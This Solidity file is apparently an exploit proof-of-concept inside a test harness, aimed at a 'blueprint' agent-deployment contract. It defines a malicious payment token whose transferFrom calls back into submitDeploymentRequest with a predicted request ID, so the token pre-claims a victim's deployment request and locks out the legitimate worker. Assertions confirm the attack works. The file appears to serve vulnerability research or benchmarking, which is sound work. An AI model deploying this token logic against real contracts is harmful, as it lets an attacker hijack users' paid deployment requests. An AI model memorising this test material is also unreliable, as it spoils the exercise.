// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract CallbackToken_108_L10_r1 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    uint256 public totalSupply;

    address public blueprint;
    bytes32 public projectId;
    string public base64Proposal;
    address public userAddress;
    bool public lastCallbackSuccess;

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "balance");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function setAttack(address _blueprint, bytes32 _projectId, string memory _base64Proposal, address _userAddress)
        external
    {
        blueprint = _blueprint;
        projectId = _projectId;
        base64Proposal = _base64Proposal;
        userAddress = _userAddress;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "balance");
        require(allowance[from][msg.sender] >= amount, "allowance");

        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        allowance[from][msg.sender] -= amount;

        if (blueprint != address(0)) {
            bytes32 requestID = keccak256(
                abi.encodePacked(block.timestamp, userAddress, base64Proposal, block.chainid, projectId, uint256(0))
            );
            (bool ok,) = blueprint.call(
                abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectId, requestID)
            );
            lastCallbackSuccess = ok;
        }

        return true;
    }
}

contract Exploit_108_L10_r1 is ExhibitHarness {
    address private victim = address(0xBEEF);
    address private legitWorker = address(0xCAFE);
    CallbackToken_108_L10_r1 private token;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        token = new CallbackToken_108_L10_r1();
        _setupPaymentToken();
        _registerBalances();

        _beforeProbe();

        bytes32 p2 = bytes32(uint256(2));
        string memory prop2 = "prop2";
        string memory url2 = "app.crestal.network";

        token.setAttack(address(blueprint), p2, prop2, victim);

        vm.prank(victim);
        bytes32 req2 = blueprint.createAgentWithToken(p2, prop2, address(0), url2, address(token));

        bytes32 predicted =
            keccak256(abi.encodePacked(block.timestamp, victim, prop2, block.chainid, p2, uint256(0)));
        assertEq(req2, predicted, "requestID mismatch");

        vm.prank(legitWorker);
        bool okAfter = _probe(
            "legitWorkerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", p2, req2)
        );
        assertFalse(okAfter, "legit worker still claimed after attack");

        (uint8 status, address worker) = _statusOf(predicted);
        assertEq(status, 2, "request not pre-claimed");
        assertEq(worker, address(token), "wrong worker");
    }

    function _setupPaymentToken() private {
        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), 100e18);

        token.mint(victim, 1000e18);
        vm.prank(victim);
        token.approve(address(blueprint), type(uint256).max);
    }

    function _registerBalances() private {
        _victim(victim);
        _attacker(address(token));
        _protocol(address(blueprint));
        _measureToken(address(token));
    }

    function _beforeProbe() private {
        bytes32 p1 = bytes32(uint256(1));
        string memory prop1 = "prop1";
        string memory url1 = "app.crestal.network";

        vm.prank(victim);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(p1, prop1, url1);

        vm.prank(legitWorker);
        bool okBefore = _probe(
            "legitWorkerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", p1, req1)
        );
        assertTrue(okBefore, "before probe failed");
    }

    function _statusOf(bytes32 requestID) private view returns (uint8 status, address worker) {
        (bool ok, bytes memory data) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", requestID)
        );
        require(ok, "staticcall failed");
        (status, worker) = abi.decode(data, (uint8, address));
    }
}
